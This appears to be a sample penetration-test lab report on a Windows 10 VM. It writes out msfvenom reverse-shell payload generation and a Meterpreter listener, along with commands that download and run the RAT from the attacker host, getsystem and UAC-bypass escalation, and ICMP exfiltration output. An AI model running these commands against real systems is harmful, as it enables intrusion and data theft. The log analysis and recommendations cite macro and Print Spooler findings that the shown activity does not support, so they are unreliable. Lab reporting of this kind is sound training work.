*Note: The following is a sample of what your final report should look like.*

# Penetration Test Report: Acme Corp Internal Network

**Date:** October 3, 2026
**Tester:** Cameron
**Target Host:** WS-ACME-042 (Windows 10 Pro)
**Objective:** Validate internal lateral movement and privilege escalation controls.

## 1. Executive Summary

The assessment identified a critical misconfiguration in the local security policy that allowed for local privilege escalation from standard user to SYSTEM. Additionally, unencrypted data staging practices were observed. These findings indicate a need for stricter application control policies and encryption requirements for temporary files.

## 2. Methodology

### Phase 0: RAT Development
**Commands Used:**
```bash
# Payload Generation
msfvenom -p windows/meterpreter/reverse_https LHOST=10.0.17.40 LPORT=14000 -f exe -o leviathan.exe
msfvenom -p windows/meterpreter/reverse_https LHOST=10.0.17.40 LPORT=15000 -f exe -o ENDGAME.exe

# Setting up the Listener
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_https
set LHOST 10.0.17.40
set LPORT 14000
exploit
```

### Phase 1: Initial Access
**Vector:** Darknet Credential Simulation
**Premise:** Infiltrating target VM through RDP in order to download malicious .exe.

**Commands Used:**
```bash
# Initiating Kali Web Server:
python3 -m http.server 9001

# Authenticating as champuser through RDP:
xfreerdp3 /v:10.0.17.57 /u:champuser

# Downloading RAT from Windows:
iwr -uri https://10.0.17.40:9001/leviathan.exe -o C:\Users\champuser\Downloads\leviathan.exe

# Running RAT from Windows:
# After changing directory to C:\Users\champuser\Downloads:
.\leviathan.exe
```

**Session Output Analysis:**
Upon execution, the following session was established:
- `[*] Started reverse TCP handler on 10.0.17.40:14000`
- `[!] https://10.0.17.40:14000 handling request from 10.0.17.57; (UUID: 543o7fte) Without a database connected that payload UUID tracking will not work!`
- `[*] Meterpreter session 2 opened (10.0.17.40:14000 -> 10.0.17.57:53088)`

### Phase 2: Enumeration
**Modules Executed:**

| Module | Command | Key Findings |
| :--- | :--- | :--- |
| sysinfo | `sysinfo` | Windows 10, Build 17763, x64 |
| getuid | `getuid` | Server username is DESKTOP-64LA2VE\champuser |
| idletime | `idletime` | User has been idle for: 1 min 49 secs |
| getsystem | `getsystem` | ... got system via technique 1 (Named Pipe Impersonation (In Memory/Admin)). |
- Was NOT expecting `getsystem` to work at all!

**Custom Script:**
Used `enum.ps1` on Kali VM, downloaded it to the Windows 10 VM by using `iwr -uri http://10.0.17.40:9001/enum.ps1 -o C:\Users\champuser\Downloads\enum.ps1`. 

The script contents on Kali:
- 
<img width="461" height="406" alt="image" src="https://github.com/user-attachments/assets/9b70ca79-4561-4064-99b0-9235108401e3" />

**Staging:**
Data compressed using `& "C:\Program Files\7-Zip/7z.exe" a enum.7z enum.ps1`
- Windows System wouldn't recognize the 7z.exe.
- Would simply just put `7z a enum.7z enum.ps1` if it did.

### Phase 3: Exfiltration
**Method:** ICMP Tunneling via `python`
**Justification:** Although not undetectable, ICMP traffic is widely allowed in order to help the overall network environment, and a suspicious ICMP packet might be overlooked if there are peak traffic hours.

**Detection Risk:**
Suspicious large payloads, inbound/outbound traffic asymmetry, and the packets themselves can be inspected, leading to quite a few options for detection.

**Verification on C2:**
```bash
$ sudo python3 icmp_receive.py
Listening for ICMP from 10.0.17.57
Received chunk 1/1
All chunks received.

$ ls -l data.7z
-rw-rw-r-- 1 champuser champuser 269 Oct 5 17:26 enum1.7z
```
<img width="295" height="417" alt="image" src="https://github.com/user-attachments/assets/67155065-2f35-4ff0-8d32-ba3c2a9ad999" />


### Phase 4: Privilege Escalation

After attempting multiple vulnerabilities such as COMahawk and LUAFV MAXIMUM_ACCESS, I landed on the msfconsole module bypassuac_comhijack.

**Vulnerability:** Windows UAC Protection Bypass via COM Handler Hijacking
**Root Cause:** The root cause originates from a trust in per-user COM Registration mixed with auto-elevated processes.
**Exploit Mechanism:** The technique hijacks the standard UAC line of events to inject a DLL, altering the outcome.

**Verification:**
```bash
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

**C2 Verification (vssadmin):**
```bash
meterpreter > shell
Microsoft Windows [Version 10.0.1763.3046]
C:\Windows\system32>vssadmin list shadows
No items found that satisfy the query.
```

### Phase 5: Log Analysis
**Sysmon Event ID 1 Findings:**

**NOTE: Copy and paste your Sysmon logs into Claude and have it format it like the table below.**

<html>
<body>
<!--StartFragment-->
Timestamp | Process | Parent | Command Line
-- | -- | -- | --
22:19:44 | VmeirAs.exe (PID 664) | — | [Event 5 – Process terminated] C:\Users\CHAMPU~1\AppData\Local\Temp\VmeirAs.exe
22:27:49 | SDXHelper.exe (PID 1472) | — | —
22:27:49 | SDXHelper.exe (PID 5568) | — | —
22:27:50 | <unknown process> (PID 1472) | — | [Event 22 – DNS] ecs.office.com → ecs.office.trafficmanager.net
22:36:48 | whoami.exe (SysWOW64, PID 5424) | — | —
22:37:01 | whoami.exe (SysWOW64, PID 4688) | — | —
22:46:12 | services.exe (PID 628) | — | [Event 13 – Registry, T1031/T1050] HKLM\...\Services\esyywz\Start = DWORD 0x3
22:46:12 | services.exe (PID 628) | — | [Event 13 – Registry, T1031/T1050] HKLM\...\Services\esyywz\ImagePath = cmd.exe /c echo esyywz > \\.\pipe\esyywz
22:46:15 | leviathan.exe (PID 1608) | — | [Event 3 – Network] C:\Users\champuser\Downloads\leviathan.exe
22:48:50 | leviathan.exe (PID 1608) | — | [Event 3 – Network] tcp, Initiated: true
22:51:14 | svchost.exe (PID 3892) | — | —
22:51:14 | cmd.exe (PID 1208) | — | —
22:51:26 | VSSVC.exe (PID 200) | — | —
22:53:23 | taskhostw.exe (PID 5748) | — | —
22:53:23 | TrustedInstaller.exe (PID 712) | — | —
22:53:23 | TiWorker.exe (WinSxS servicing stack, PID 6076) | — | —
22:57:31 | taskhostw.exe (PID 4940) | — | —
22:58:02 | SppExtComObj.exe (PID 5684) | — | [Event 22 – DNS] _ldap._tcp.dc._msdcs.WORKGROUP (status 9003)
22:58:03 | SppExtComObj.exe (PID 5684) | — | [Event 22 – DNS] _VLMCS._TCP (status 9003)
23:01:49 | taskhostw.exe (PID 3468) | — | —
23:09:51 | leviathan.exe (PID 1608) | — | [Event 3 – Network] C:\Users\champuser\Downloads\leviathan.exe
23:10:23 | taskhostw.exe (PID 2504) | — | —
23:10:23 | TrustedInstaller.exe (PID 4136) | — | —
23:10:23 | TiWorker.exe (WinSxS servicing stack, PID 3652) | — | —

<!--EndFragment-->
</body>
</html>
**Analysis:**
The initial macro execution spawned `cmd.exe` from `WINWORD.EXE`, which is a strong indicator of compromise. However, the subsequent PowerShell execution was obfuscated and did not trigger standard AMSI logging due to a misconfigured policy.

## 3. Recommendations

1.  Implement Application Control (WDAC) to prevent Office applications from spawning command interpreters.
2.  Enable PowerShell Script Block Logging to capture encoded commands.
3.  Patch the Print Spooler service or disable it if not required.
```
